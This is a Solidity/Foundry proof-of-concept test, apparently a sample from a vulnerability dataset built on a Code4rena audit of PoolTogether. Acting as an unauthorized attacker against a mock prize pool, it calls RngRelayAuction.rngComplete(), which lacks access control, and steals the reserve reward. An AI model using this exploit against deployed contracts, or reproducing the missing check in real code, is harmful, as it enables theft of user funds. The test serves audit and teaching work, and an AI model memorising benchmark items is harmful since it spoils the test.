// SPDX-License-Identifier: MIT
// sample_id: ac_code4rena/2023-08-pooltogether__H2
// Bug: RngRelayAuction.rngComplete() has no access control check restricting callers to rngAuctionRelayer.
// Test calls rngComplete() as an unauthorized attacker and verifies the attacker steals the reserve reward and locks sequenceId 1.
pragma solidity ^0.8.19;

import "forge-std/Test.sol";
import {
    RngRelayAuction,
    PrizePool,
    AuctionResult,
    UD2x18
} from "../../contracts/code4rena/2023-08-pooltogether/H2_RngRelayAuction.sol";

contract MockPrizePool {
    uint256 public reserve = 1000e18;
    uint256 public reserveForOpenDraw = 0;
    uint32 public lastClosedDrawId;
    mapping(address => uint256) public rewardsWithdrawn;

    function closeDraw(uint256) external returns (uint32) {
        lastClosedDrawId += 1;
        return lastClosedDrawId;
    }

    function withdrawReserve(address to, uint104 amount) external {
        reserve -= amount;
        rewardsWithdrawn[to] += amount;
    }
}

contract RngRelayAuctionPocTest is Test {
    RngRelayAuction public relayAuction;
    MockPrizePool public mockPrizePool;
    address public relayer = makeAddr("relayer");
    address public attacker = makeAddr("attacker");

    function setUp() public {
        mockPrizePool = new MockPrizePool();
        relayAuction = new RngRelayAuction(
            PrizePool(address(mockPrizePool)),
            relayer,
            1 hours,
            30 minutes
        );
    }

    function test_rngComplete_stealReward() public {
        AuctionResult memory rngResult = AuctionResult({
            recipient: attacker,
            rewardFraction: UD2x18.wrap(0.1e18) // 10%
        });

        vm.warp(block.timestamp + 30 minutes);
        vm.prank(attacker);
        relayAuction.rngComplete(
            12345,
            block.timestamp - 30 minutes,
            attacker,
            1,
            rngResult
        );

        assertGt(mockPrizePool.rewardsWithdrawn(attacker), 0);
        assertTrue(relayAuction.isSequenceCompleted(1));
        assertEq(mockPrizePool.lastClosedDrawId(), 1);
    }
}
